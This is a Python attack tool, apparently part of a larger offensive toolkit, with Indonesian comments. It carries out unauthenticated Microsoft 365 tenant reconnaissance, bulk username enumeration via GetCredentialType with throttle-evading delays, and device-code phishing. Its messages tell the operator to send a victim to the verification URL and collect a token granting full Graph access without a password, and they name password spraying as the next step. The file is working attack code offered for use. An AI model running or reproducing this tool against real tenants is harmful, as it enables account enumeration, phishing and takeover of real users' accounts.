#!/usr/bin/env python3
"""offensive-m365 - tenant recon before a password attack.

Unauthenticated Microsoft 365 reconnaissance: tenant id from the OpenID
configuration, federation protocol from GetUserRealm, user existence from
GetCredentialType, and the authentication policy surface. One account per query,
with jitter, because this endpoint counts.
"""
import argparse
import json
import os
import sys
import time
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

LOGIN = "https://login.microsoftonline.com"


def tenant_info(domain, timeout):
    url = f"{LOGIN}/{domain}/v2.0/.well-known/openid-configuration"
    r = net.get(url, timeout=timeout)
    if r.status != 200:
        return None
    try:
        d = json.loads(r.text)
    except Exception:
        return None
    issuer = d.get("issuer", "")
    tid = issuer.split("/")[3] if len(issuer.split("/")) > 3 else ""
    return {"tenant_id": tid, "authorization_endpoint": d.get("authorization_endpoint"),
            "token_endpoint": d.get("token_endpoint"),
            "device_code": d.get("device_authorization_endpoint")}


def realm(domain, timeout):
    r = net.get(f"{LOGIN}/common/GetUserRealm.srf?login=admin@{domain}&json=1",
                timeout=timeout)
    if r.status != 200:
        return {}
    try:
        d = json.loads(r.text)
    except Exception:
        return {}
    return {"valid_domain": d.get("ValidDomain"),
            "auth_protocol": d.get("NameSpaceType"),
            "federation": d.get("AuthURL") or d.get("FederationBrandName")}


def exists(user, domain, timeout):
    body = json.dumps({"Username": f"{user}@{domain}", "isOtherIdpSupported": True,
                       "checkPhones": False, "isRemoteNGCSupported": True,
                       "isCookieBannerShown": False, "isFidoSupported": False,
                       "originalRequest": "", "country": "ID", "forceotclogin": False,
                       "isExternalFederationDisallowed": False,
                       "isRemoteConnectSupported": False, "federationFlags": 0})
    r = net.post(f"{LOGIN}/common/GetCredentialType?mkt=en-US", data=body,
                 headers={"Content-Type": "application/json",
                          "Origin": "https://login.microsoftonline.com"},
                 timeout=timeout)
    if r.status != 200:
        return None
    try:
        d = json.loads(r.text)
    except Exception:
        return None
    return {"if_exists": d.get("IfExistsResult"), "has_password": d.get("HasPassword"),
            "mfa": d.get("IsMsaIfExistsResult") if "IsMsaIfExistsResult" in d else None,
            "throttled": d.get("ThrottleStatus")}


def device_code(domain, timeout, client_id):
    """Alur device-code (dipakai phish modern): user memasukkan kode, token mendarat."""
    body = urllib.parse.urlencode({"client_id": client_id,
                                   "scope": "openid profile offline_access "
                                            "https://graph.microsoft.com/.default"})
    r = net.post(f"{LOGIN}/{domain}/oauth2/v2.0/devicecode", data=body,
                 headers={"Content-Type": "application/x-www-form-urlencoded"},
                 timeout=timeout)
    try:
        return json.loads(r.text)
    except Exception:
        return {"error": r.status, "body": r.text[:200]}


def run(a):
    log.banner(f"m365 {a.domain}")
    info = tenant_info(a.domain, a.timeout)
    if info:
        log.ok(f"tenant id: {info['tenant_id']}")
        log.raw(f"    token endpoint: {info['token_endpoint']}")
    else:
        log.warn("bukan tenant M365 (openid config tidak ada)")
        return 1

    rlm = realm(a.domain, a.timeout)
    if rlm:
        log.ok(f"auth: {rlm.get('auth_protocol')} valid={rlm.get('valid_domain')}")
        if rlm.get("federation"):
            log.info(f"federated ke: {rlm['federation']}")

    if a.users:
        users = log.read_list(a.users)
        log.info(f"cek keberadaan {len(users)} user")
        found = []
        for u in users:
            res = exists(u.strip(), a.domain, a.timeout)
            if res is None:
                continue
            n = res.get("if_exists")
            # 0 = ada, 1 = tidak ada, 5 = ada di domain lain, 4 = unknown
            if n == 0:
                log.ok(f"{u} ADA (has_password={res.get('has_password')})")
                found.append(u)
            elif n == 1:
                log.info(f"{u} tidak ada")
            time.sleep(a.delay)
        log.ok(f"{len(found)} akun valid dari {len(users)}")
        if a.out and found:
            log.save(os.path.dirname(a.out) or ".", os.path.basename(a.out),
                     "\n".join(found))

    log.info("langkah berikutnya: password spray terkontrol (1 password, jeda), "
             "device-code phishing, atau ADFS/SAML jika federated")

    if a.device_code:
        dd = device_code(a.domain, a.timeout, a.client_id)
        if dd.get("user_code"):
            log.ok(f"user_code: {dd['user_code']}")
            log.ok(f"verifikasi: {dd.get('verification_uri')}")
            log.info("kirim korban ke URL itu dengan kode di atas; sesi mendarat "
                     "di endpoint token")
            log.raw(f"    poll: {LOGIN}/{a.domain}/oauth2/v2.0/token "
                    f"-d grant_type=device_code -d code={dd.get('device_code', '')[:12]}...")
            log.info("token yang didapat = akses Graph penuh, tanpa password")
        else:
            log.warn(f"device code gagal: {dd}")
    if a.evidence:
        log.evidence(a.evidence, "m365.jsonl", {"domain": a.domain, "tenant": info})
    return 0


def add_args(p):
    p.add_argument("domain")
    p.add_argument("--users", default="", help="file daftar username (tanpa @domain)")
    p.add_argument("--delay", type=float, default=1.5)
    p.add_argument("--device-code", action="store_true")
    p.add_argument("--client-id", default="d3590ed6-52b3-4102-aeff-aad2292ab01c",
                   help="default: Microsoft Office (publik)")
    p.add_argument("--out", default="")
    p.add_argument("--timeout", type=float, default=15)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_m365", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
